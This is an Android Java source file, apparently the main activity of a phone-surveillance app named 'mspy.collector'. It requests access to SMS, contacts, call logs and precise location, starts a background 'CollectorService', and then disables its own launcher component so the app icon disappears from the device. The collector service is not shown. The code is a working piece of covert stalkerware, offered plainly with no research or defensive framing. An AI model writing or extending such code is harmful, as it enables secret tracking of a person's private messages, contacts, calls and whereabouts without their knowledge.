package com.mspy.collector;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Bundle;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import com.mspy.collector.services.CollectorService;

public class MainActivity extends AppCompatActivity {
    private static final int PERM_REQUEST = 100;
    private static final String[] PERMISSIONS = {
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.POST_NOTIFICATIONS,
    };
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        ActivityCompat.requestPermissions(this, PERMISSIONS, PERM_REQUEST);
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERM_REQUEST) {
            startForegroundService(new Intent(this, CollectorService.class));
            getPackageManager().setComponentEnabledSetting(
                getComponentName(),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            );
            finish();
        }
    }
}
